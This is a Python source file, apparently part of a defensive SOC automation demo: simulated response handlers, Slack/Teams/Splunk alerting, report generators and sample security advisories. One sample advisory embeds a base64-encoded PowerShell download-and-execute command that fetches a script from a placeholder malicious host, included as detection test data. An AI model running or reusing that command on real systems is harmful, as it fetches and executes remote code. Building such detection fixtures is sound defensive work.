        domain = decision.get('target', f"malicious-{random.randint(1000, 9999)}.com")
        return {
            'action': 'BLOCK_DOMAIN',
            'domain': domain,
            'dns_sinkhole': 'https://api.dns.example.com/v1/block',
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': f'Domain {domain} blocked via DNS sinkhole'
        }
    
    def _handle_escalate(self, decision: Dict, tenant: str) -> Dict:
        """Simulate escalation to SOC Tier 2."""
        return {
            'action': 'ESCALATE',
            'escalation_team': 'SOC_TIER2',
            'severity': decision.get('threat_level', 'HIGH'),
            'ticket_id': f"TKT-{random.randint(10000, 99999)}",
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': 'Alert escalated to Tier 2 analysts'
        }
    
    def _handle_create_ticket(self, decision: Dict, tenant: str) -> Dict:
        """Simulate incident ticket creation."""
        return {
            'action': 'CREATE_TICKET',
            'ticket_id': f"INC-{random.randint(10000, 99999)}",
            'platform': 'TheHive',
            'severity': decision.get('threat_level', 'MEDIUM'),
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': 'Incident ticket created successfully'
        }
    
    def _handle_log_only(self, decision: Dict, tenant: str) -> Dict:
        """Handle log-only action."""
        return {
            'action': 'LOG_ONLY',
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': 'Advisory logged with no action taken'
        }
    
    def _handle_none(self, decision: Dict, tenant: str) -> Dict:
        """Handle no action."""
        return {
            'action': 'NONE',
            'timestamp': datetime.now().isoformat(),
            'status': 'SUCCESS',
            'details': 'No action required'
        }
    
    def _handle_unknown(self, decision: Dict, tenant: str) -> Dict:
        """Handle unknown action type."""
        return {
            'action': 'UNKNOWN',
            'timestamp': datetime.now().isoformat(),
            'status': 'FAILED',
            'details': f"Unknown action type: {decision.get('action', 'NONE')}"
        }


# ============================================================================
# SECTION 9: ALERT ENGINE (SLACK, TEAMS, SIEM)
# ============================================================================

class AlertEngine:
    """
    Multi-channel alerting engine with Slack, Teams, and SIEM integration.
    """
    
    def __init__(self, logger: Logger):
        self.logger = logger
    
    def send_alert(self, decision: Dict, advisory: Dict, result: Dict) -> Dict:
        """
        Send alerts to configured channels.
        
        Args:
            decision: AI decision
            advisory: Original advisory
            result: SOAR action result
            
        Returns:
            Dict: Alert delivery status
        """
        self.logger.info("Sending alerts...")
        
        alert_data = self._build_alert_data(decision, advisory, result)
        
        results = {
            'slack': self._send_slack(alert_data),
            'teams': self._send_teams(alert_data),
            'siem': self._send_siem(alert_data)
        }
        
        return results
    
    def _build_alert_data(self, decision: Dict, advisory: Dict, result: Dict) -> Dict:
        """Build alert data structure."""
        return {
            'title': f"AI-Powered SOC Alert: {decision.get('classification', 'Security')}",
            'severity': decision.get('threat_level', 'MEDIUM'),
            'description': advisory.get('description', ''),
            'source': advisory.get('source', 'Unknown'),
            'action': decision.get('action', 'LOG_ONLY'),
            'action_result': result.get('status', 'PENDING'),
            'confidence': decision.get('confidence', 0.0),
            'timestamp': datetime.now().isoformat(),
            'id': advisory.get('advisory_id', '')
        }
    
    def _send_slack(self, alert_data: Dict) -> Dict:
        """Send alert to Slack."""
        if not Configuration.SLACK_WEBHOOK_URL:
            return {'status': 'SKIPPED', 'message': 'No Slack webhook configured'}
        
        try:
            payload = {
                'text': f"*{alert_data['title']}*",
                'attachments': [
                    {
                        'color': self._get_color(alert_data['severity']),
                        'fields': [
                            {'title': 'Severity', 'value': alert_data['severity'], 'short': True},
                            {'title': 'Action', 'value': alert_data['action'], 'short': True},
                            {'title': 'Confidence', 'value': f"{alert_data['confidence']:.2f}", 'short': True},
                            {'title': 'Source', 'value': alert_data['source'], 'short': True},
                            {'title': 'Description', 'value': alert_data['description'][:200], 'short': False}
                        ],
                        'footer': f"AI-SOC | {alert_data['timestamp']}"
                    }
                ]
            }
            
            response = requests.post(Configuration.SLACK_WEBHOOK_URL, json=payload, timeout=10)
            if response.status_code == 200:
                return {'status': 'SUCCESS', 'message': 'Slack alert sent'}
            else:
                return {'status': 'FAILED', 'message': f'HTTP {response.status_code}'}
        except Exception as e:
            self.logger.error(f"Slack alert failed: {str(e)}")
            return {'status': 'FAILED', 'message': str(e)}
    
    def _send_teams(self, alert_data: Dict) -> Dict:
        """Send alert to Microsoft Teams."""
        if not Configuration.TEAMS_WEBHOOK_URL:
            return {'status': 'SKIPPED', 'message': 'No Teams webhook configured'}
        
        try:
            payload = {
                'type': 'message',
                'attachments': [
                    {
                        'contentType': 'application/vnd.microsoft.card.adaptive',
                        'content': {
                            'type': 'AdaptiveCard',
                            'version': '1.2',
                            'body': [
                                {'type': 'TextBlock', 'text': alert_data['title'], 'weight': 'bolder', 'size': 'large'},
                                {'type': 'FactSet', 'facts': [
                                    {'title': 'Severity', 'value': alert_data['severity']},
                                    {'title': 'Action', 'value': alert_data['action']},
                                    {'title': 'Confidence', 'value': f"{alert_data['confidence']:.2f}"}
                                ]},
                                {'type': 'TextBlock', 'text': alert_data['description'], 'wrap': True}
                            ]
                        }
                    }
                ]
            }
            
            response = requests.post(Configuration.TEAMS_WEBHOOK_URL, json=payload, timeout=10)
            if response.status_code == 200:
                return {'status': 'SUCCESS', 'message': 'Teams alert sent'}
            else:
                return {'status': 'FAILED', 'message': f'HTTP {response.status_code}'}
        except Exception as e:
            self.logger.error(f"Teams alert failed: {str(e)}")
            return {'status': 'FAILED', 'message': str(e)}
    
    def _send_siem(self, alert_data: Dict) -> Dict:
        """Send alert to SIEM (Splunk HEC)."""
        if not Configuration.SPLUNK_HEC_URL:
            return {'status': 'SKIPPED', 'message': 'No SIEM configured'}
        
        try:
            payload = {
                'time': datetime.now().timestamp(),
                'host': 'ai-soc-platform',
                'source': 'ai_soc_automation',
                'sourcetype': 'ai_soc_alerts',
                'event': alert_data
            }
            
            headers = {'Authorization': f"Splunk {Configuration.SPLUNK_HEC_TOKEN}"}
            response = requests.post(Configuration.SPLUNK_HEC_URL, json=payload, headers=headers, timeout=10)
            
            if response.status_code == 200:
                return {'status': 'SUCCESS', 'message': 'SIEM alert sent'}
            else:
                return {'status': 'FAILED', 'message': f'HTTP {response.status_code}'}
        except Exception as e:
            self.logger.error(f"SIEM alert failed: {str(e)}")
            return {'status': 'FAILED', 'message': str(e)}
    
    def _get_color(self, severity: str) -> str:
        """Get color for severity level."""
        colors = {
            'CRITICAL': '#FF0000',
            'HIGH': '#FF6600',
            'MEDIUM': '#FFCC00',
            'LOW': '#00CC66'
        }
        return colors.get(severity, '#999999')


# ============================================================================
# SECTION 10: REPORT GENERATOR
# ============================================================================

class ReportGenerator:
    """
    Advanced report generation with multiple formats and visualizations.
    """
    
    def __init__(self, logger: Logger, db_manager: DatabaseManager = None):
        self.logger = logger
        self.db = db_manager
        self.timestamp = datetime.now()
    
    def generate_console_report(self, decision: Dict, advisory: Dict, result: Dict) -> str:
        """Generate a detailed console report."""
        report = []
        report.append("")
        report.append("=" * 80)
        report.append("AI-POWERED SOC AUTOMATION - DECISION REPORT")
        report.append("=" * 80)
        report.append(f"Generated: {self.timestamp.strftime('%Y-%m-%d %H:%M:%S')}")
        report.append("-" * 80)
        report.append("")
        
        report.append("ADVISORY SUMMARY:")
        report.append(f"  ID: {advisory.get('advisory_id', 'Unknown')}")
        report.append(f"  Source: {advisory.get('source', 'Unknown')}")
        report.append(f"  Severity: {advisory.get('severity', 'UNKNOWN')}")
        report.append(f"  Description: {advisory.get('description', '')}")
        report.append("")
        
        report.append("AI ANALYSIS:")
        report.append(f"  Classification: {decision.get('classification', 'UNKNOWN')}")
        report.append(f"  Threat Level: {decision.get('threat_level', 'UNKNOWN')}")
        report.append(f"  Action: {decision.get('action', 'NONE')}")
        report.append(f"  Confidence: {decision.get('confidence', 0.0):.2f}")
        report.append(f"  Reasoning: {decision.get('reasoning', 'No reasoning provided.')}")
        report.append("")
        
        if decision.get('mitre_techniques'):
            report.append("MITRE ATT&CK TECHNIQUES:")
            for technique in decision['mitre_techniques']:
                report.append(f"  - {technique}")
            report.append("")
        
        report.append("SOAR ACTION:")
        report.append(f"  Type: {result.get('action', 'UNKNOWN')}")
        report.append(f"  Status: {result.get('status', 'PENDING')}")
        report.append(f"  Details: {result.get('details', 'No details available')}")
        report.append("")
        
        report.append("=" * 80)
        return "\n".join(report)
    
    def generate_html_report(self, stats: Dict, decisions: List[Dict] = None) -> str:
        """Generate an executive HTML dashboard."""
        timestamp = self.timestamp.strftime('%Y-%m-%d %H:%M:%S')
        total_advisories = stats.get('total_advisories', 0)
        total_decisions = stats.get('total_decisions', 0)
        total_actions = stats.get('total_actions', 0)
        
        severity_dist = stats.get('severity_distribution', {})
        action_dist = stats.get('action_distribution', {})
        
        html = f"""<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>AI-Powered SOC Automation - Dashboard</title>
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{ font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #0a0a1a; color: #e0e0e0; padding: 20px; }}
        .container {{ max-width: 1400px; margin: 0 auto; background: #12122a; padding: 30px; border-radius: 8px; border: 1px solid #2a2a4a; }}
        h1 {{ color: #00d4ff; border-bottom: 2px solid #00d4ff; padding-bottom: 15px; }}
        h2 {{ color: #00d4ff; margin-top: 25px; }}
        .header {{ display: flex; gap: 30px; margin: 20px 0; padding: 15px; background: #1a1a3a; border-radius: 4px; flex-wrap: wrap; }}
        .header div {{ font-size: 14px; }}
        .header strong {{ color: #00d4ff; }}
        .stats-grid {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin: 20px 0; }}
        .stat-card {{ background: #1a1a3a; padding: 20px; border-radius: 6px; text-align: center; border: 1px solid #2a2a4a; }}
        .stat-card .number {{ font-size: 36px; font-weight: bold; color: #00d4ff; }}
        .stat-card .label {{ font-size: 12px; color: #8888aa; }}
        .dist-grid {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(250px, 1fr)); gap: 15px; }}
        .dist-card {{ background: #1a1a3a; padding: 15px; border-radius: 6px; border: 1px solid #2a2a4a; }}
        .dist-card .item {{ display: flex; justify-content: space-between; padding: 5px 0; border-bottom: 1px solid #2a2a4a; }}
        .footer {{ margin-top: 30px; padding-top: 15px; border-top: 1px solid #2a2a4a; font-size: 12px; color: #666688; text-align: center; }}
        .badge {{ display: inline-block; padding: 2px 10px; border-radius: 10px; font-size: 11px; }}
        .badge-critical {{ background: #ff0040; }}
        .badge-high {{ background: #ff6600; }}
        .badge-medium {{ background: #ffcc00; color: #0a0a1a; }}
        .badge-low {{ background: #00cc66; color: #0a0a1a; }}
    </style>
</head>
<body>
    <div class="container">
        <h1>AI-Powered SOC Automation Dashboard</h1>
        <div class="header">
            <div><strong>Report Generated:</strong> {timestamp}</div>
            <div><strong>Status:</strong> Active</div>
            <div><strong>LLM Model:</strong> {Configuration.DEFAULT_LLM_MODEL}</div>
        </div>
        
        <h2>Platform Statistics</h2>
        <div class="stats-grid">
            <div class="stat-card"><div class="number">{total_advisories}</div><div class="label">Advisories Processed</div></div>
            <div class="stat-card"><div class="number">{total_decisions}</div><div class="label">AI Decisions</div></div>
            <div class="stat-card"><div class="number">{total_actions}</div><div class="label">SOAR Actions</div></div>
        </div>
        
        <h2>Distribution</h2>
        <div class="dist-grid">
            <div class="dist-card">
                <h3>Severity Distribution</h3>
"""
        for severity, count in severity_dist.items():
            badge_class = f"badge-{severity.lower()}" if severity.lower() in ['critical', 'high', 'medium', 'low'] else "badge-medium"
            html += f'<div class="item"><span class="badge {badge_class}">{severity}</span><span>{count}</span></div>'
        
        html += """
            </div>
            <div class="dist-card">
                <h3>Action Distribution</h3>
"""
        for action, count in action_dist.items():
            html += f'<div class="item"><span>{action}</span><span>{count}</span></div>'
        
        html += """
            </div>
        </div>
        
        <div class="footer">Generated by AI-Powered SOC Automation v3.0.0</div>
    </div>
</body>
</html>
"""
        return html
    
    def generate_json_report(self, decision: Dict, advisory: Dict, result: Dict) -> str:
        """Generate a JSON report."""
        report_data = {
            'generated': self.timestamp.isoformat(),
            'advisory': advisory,
            'decision': decision,
            'action': result,
            'metadata': {
                'version': '3.0.0',
                'llm_model': Configuration.DEFAULT_LLM_MODEL
            }
        }
        return json.dumps(report_data, indent=2)
    
    def generate_csv_report(self, decisions: List[Dict]) -> str:
        """Generate a CSV report for analysis."""
        import csv
        from io import StringIO
        
        output = StringIO()
        writer = csv.writer(output)
        
        writer.writerow([
            'Timestamp', 'Advisory ID', 'Severity', 'Classification',
            'Action', 'Confidence', 'Threat Level', 'Source'
        ])
        
        for decision in decisions:
            writer.writerow([
                decision.get('timestamp', ''),
                decision.get('advisory_id', ''),
                decision.get('severity', ''),
                decision.get('classification', ''),
                decision.get('action', ''),
                decision.get('confidence', 0.0),
                decision.get('threat_level', ''),
                decision.get('source', '')
            ])
        
        return output.getvalue()


# ============================================================================
# SECTION 11: MAIN APPLICATION
# ============================================================================

class AIPoweredSOCPlatform:
    """
    Main orchestrator for the AI-Powered SOC Automation platform.
    """
    
    def __init__(self):
        self.logger = Logger()
        self.db = DatabaseManager(logger=self.logger)
        self.intel = ThreatIntelligenceEngine(self.db, self.logger)
        self.mitre = MitreAttackEngine(self.logger)
        self.ai = AIEngine(self.logger, self.db)
        self.soar = SOAREngine(self.logger, self.db)
        self.alert = AlertEngine(self.logger)
        self.reporting = ReportGenerator(self.logger, self.db)
        self.processing_queue = queue.Queue()
    
    def process_advisory(self, advisory: Dict, tenant: str = "default") -> Dict:
        """
        Process a security advisory through the entire pipeline.
        """
        self.logger.info(f"Processing advisory for tenant: {tenant}")
        
        # Step 1: Log the advisory
        advisory_id = self.db.log_advisory(advisory)
        advisory['advisory_id'] = advisory_id
        advisory['tenant'] = tenant
        
        # Step 2: Enrich with threat intelligence
        enriched_data = self._enrich_advisory(advisory)
        advisory['enriched'] = enriched_data
        
        # Step 3: Map MITRE ATT&CK techniques
        mitre_techniques = self.mitre.map_techniques(
            advisory.get('description', ''),
            advisory.get('details', {})
        )
        
        # Step 4: AI Analysis
        ai_decision = self.ai.analyze_advisory(advisory, tenant)
        ai_decision['advisory_id'] = advisory_id
        ai_decision['mitre_techniques'] = mitre_techniques
        ai_decision['tenant'] = tenant
        
        # Step 5: Log AI Decision
        decision_id = self.db.log_decision(ai_decision)
        ai_decision['decision_id'] = decision_id
        ai_decision['target'] = advisory.get('details', {}).get('target', 'Unknown')
        
        # Step 6: Execute SOAR Action
        action_result = self.soar.execute_action(ai_decision, tenant)
        
        # Step 7: Send Alerts
        if ai_decision.get('threat_level') in ['CRITICAL', 'HIGH']:
            alert_results = self.alert.send_alert(ai_decision, advisory, action_result)
        else:
            alert_results = {'status': 'SKIPPED', 'message': 'Alert threshold not met'}
        
        # Step 8: Generate reports
        console_report = self.reporting.generate_console_report(ai_decision, advisory, action_result)
        print(console_report)
        
        return {
            'advisory_id': advisory_id,
            'decision_id': decision_id,
            'decision': ai_decision,
            'action': action_result,
            'alerts': alert_results
        }
    
    def _enrich_advisory(self, advisory: Dict) -> Dict:
        """Enrich advisory with threat intelligence."""
        enriched = {}
        details = advisory.get('details', {})
        
        # Check for IP addresses
        description = advisory.get('description', '')
        ip_pattern = r'\b(?:\d{1,3}\.){3}\d{1,3}\b'
        ips = re.findall(ip_pattern, description)
        if ips:
            for ip in ips[:2]:
                enriched[ip] = self.intel.enrich_indicator(ip)
        
        # Check for CVE patterns
        cve_pattern = r'CVE-\d{4}-\d{4,7}'
        cves = re.findall(cve_pattern, description, re.IGNORECASE)
        if cves:
            for cve in cves[:2]:
                enriched[cve] = self.intel.enrich_indicator(cve.upper())
        
        return enriched
    
    def run_demo(self):
        """Run a comprehensive demonstration."""
        self.logger.info("Starting platform demonstration...")
        
        sample_advisories = [
            {
                'severity': 'CRITICAL',
                'source': 'EDR_001',
                'description': 'Suspicious PowerShell execution with encoded command on endpoint DEV-1001. Command contains Invoke-Expression with Base64 encoded payload.',
                'details': {
                    'target': 'DEV-1001',
                    'command': 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBtAGEAbABpAGMAaQBvAHUAcwAuAGMAbwBtAC8AcwBjAHIAaQBwAHQALgBwAHMAMQAnACkA',
                    'user': 'admin@demo.com',
                    'process_id': '4567'
                }
            },
            {
                'severity': 'HIGH',
                'source': 'Firewall_003',
                'description': 'Outbound connection detected to known malicious IP 203.0.113.5 on port 443. IP identified as C2 infrastructure for APT29.',
                'details': {
                    'target': '203.0.113.5',
                    'port': '443',
                    'protocol': 'HTTPS',
                    'bytes': '1024'
                }
            },
            {
                'severity': 'HIGH',
                'source': 'EDR_002',
                'description': 'Ransomware indicators detected on endpoint DEV-2003. File encryption activity and ransom note creation observed.',
                'details': {
                    'target': 'DEV-2003',
                    'file_extensions': ['.encrypted', '.lock'],
                    'ransom_note': 'README.txt',
                    'process': 'encryptor.exe'
                }
            },
            {
                'severity': 'MEDIUM',
                'source': 'SIEM_005',
                'description': 'Multiple failed login attempts (15 attempts) for privileged user admin@demo.com from IP 10.0.1.25 over 5 minutes.',
                'details': {
                    'target': 'admin@demo.com',
                    'attempts': '15',
                    'source_ip': '10.0.1.25',
                    'time_window': '5 minutes'
                }
            },
            {
                'severity': 'CRITICAL',
                'source': 'CTI_001',
                'description': 'CVE-2026-12345 detected in production environment. Critical vulnerability with known exploit in the wild. Affects Apache Tomcat version 9.x.',
                'details': {
                    'target': 'CVE-2026-12345',
                    'product': 'Apache Tomcat',
                    'version': '9.0.x',
                    'patch_available': 'Yes'
                }
            }
        ]
        
        print("\n" + "=" * 80)
        print("AI-POWERED SOC AUTOMATION - DEMO")
        print("=" * 80)
        print("Processing sample advisories through the full pipeline...")
        print("-" * 80)
        
        results = []
        for idx, advisory in enumerate(sample_advisories, 1):
            print(f"\n\n>>> Processing Advisory {idx}: {advisory['description'][:60]}...")
            result = self.process_advisory(advisory)
            results.append(result)
            time.sleep(1)
        
        # Generate comprehensive reports
        print("\n" + "=" * 80)
        print("GENERATING REPORTS")
        print("=" * 80)
        
        stats = self.db.get_statistics()
        
        os.makedirs(Configuration.OUTPUT_DIR, exist_ok=True)
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        
        # HTML Report
        html_content = self.reporting.generate_html_report(stats)
        html_file = f"{Configuration.OUTPUT_DIR}/ai_soc_report_{timestamp}.html"
        with open(html_file, 'w') as f:
            f.write(html_content)
        print(f"  HTML report saved: {html_file}")
        
        # Statistics JSON
        json_file = f"{Configuration.OUTPUT_DIR}/ai_soc_stats_{timestamp}.json"
        with open(json_file, 'w') as f:
            json.dump(stats, f, indent=2)
        print(f"  Statistics JSON saved: {json_file}")
        
        print("\n" + "=" * 80)
        print("DEMO COMPLETE")
        print("=" * 80)
        print(f"Total advisories processed: {len(sample_advisories)}")
        print(f"Reports saved to: {Configuration.OUTPUT_DIR}/")
        
        return results


def main():
    """Main entry point."""
    platform = AIPoweredSOCPlatform()
    
    while True:
        print("\n" + "=" * 60)
        print("AI-POWERED SOC AUTOMATION")
        print("=" * 60)
        print("1. Run Demonstration")
        print("2. Process Custom Advisory")
        print("3. View Statistics")
        print("4. Generate Reports")
        print("5. Check LLM Status")
        print("6. Exit")
        
        choice = input("\nSelect option (1-6): ").strip()
        
        if choice == '1':
            platform.run_demo()
        
        elif choice == '2':
            print("\nEnter advisory details:")
            severity = input("  Severity (CRITICAL/HIGH/MEDIUM/LOW): ").strip() or "MEDIUM"
            source = input("  Source (e.g., EDR_001): ").strip() or "CUSTOM"
            description = input("  Description: ").strip() or "Custom security advisory"
            target = input("  Target (optional): ").strip() or "Unknown"
            tenant = input("  Tenant (default/enterprise/govcloud): ").strip() or "default"
            
            advisory = {
                'severity': severity.upper(),
                'source': source,
                'description': description,
                'details': {'target': target},
                'tenant': tenant
            }
            
            platform.process_advisory(advisory, tenant)
        
        elif choice == '3':
            tenant = input("Enter tenant (or press Enter for all): ").strip() or None
            stats = platform.db.get_statistics(tenant)
            print("\n" + "=" * 50)
            print(f"PLATFORM STATISTICS" + (f" (Tenant: {tenant})" if tenant else " (All Tenants)"))
            print("=" * 50)
            print(f"Total Advisories: {stats['total_advisories']}")
            print(f"Total AI Decisions: {stats['total_decisions']}")
            print(f"Total SOAR Actions: {stats['total_actions']}")
            if stats.get('severity_distribution'):
                print("\nSeverity Distribution:")
                for severity, count in stats['severity_distribution'].items():
                    print(f"  {severity}: {count}")
            if stats.get('action_distribution'):
                print("\nAction Distribution:")
                for action, count in stats['action_distribution'].items():
                    print(f"  {action}: {count}")
        
        elif choice == '4':
            print("\nGenerating reports...")
            stats = platform.db.get_statistics()
            os.makedirs(Configuration.OUTPUT_DIR, exist_ok=True)
            timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
            
            html_content = platform.reporting.generate_html_report(stats)
            html_file = f"{Configuration.OUTPUT_DIR}/ai_soc_report_{timestamp}.html"
            with open(html_file, 'w') as f:
                f.write(html_content)
            print(f"  HTML report saved: {html_file}")
            
            json_file = f"{Configuration.OUTPUT_DIR}/ai_soc_stats_{timestamp}.json"
            with open(json_file, 'w') as f:
                json.dump(stats, f, indent=2)
            print(f"  Statistics JSON saved: {json_file}")
            
            # Get recent decisions for CSV
            decisions = platform.db.execute_query(
                "SELECT d.*, a.severity, a.source FROM decisions d JOIN advisories a ON d.advisory_id = a.advisory_id ORDER BY d.timestamp DESC LIMIT 100"
            )
            if decisions:
                csv_content = platform.reporting.generate_csv_report(decisions)
                csv_file = f"{Configuration.OUTPUT_DIR}/ai_soc_decisions_{timestamp}.csv"
                with open(csv_file, 'w') as f:
                    f.write(csv_content)
                print(f"  Decisions CSV saved: {csv_file}")
        
        elif choice == '5':
            print("\nChecking LLM status...")
            if platform.ai.is_ollama_available:
                print(f"  ✅ Ollama is available (Model: {Configuration.DEFAULT_LLM_MODEL})")
                try:
                    response = requests.get("http://localhost:11434/api/tags", timeout=5)
                    if response.status_code == 200:
                        models = response.json().get('models', [])
                        if models:
                            print("  Available models:")
                            for model in models:
                                print(f"    - {model.get('name', 'Unknown')}")
                        else:
                            print("  No models found. Pull a model with: ollama pull mistral")
                except:
                    pass
            else:
                print("  ❌ Ollama is not running")
                print("  Install Ollama from: https://ollama.ai/")
                print("  Then run: ollama pull mistral")
                print("  And start: ollama serve")
        
        elif choice == '6':
            print("\nExiting AI-Powered SOC Automation.")
            break
        
        else:
            print("Invalid option. Please select 1-6.")


if __name__ == "__main__":
    main()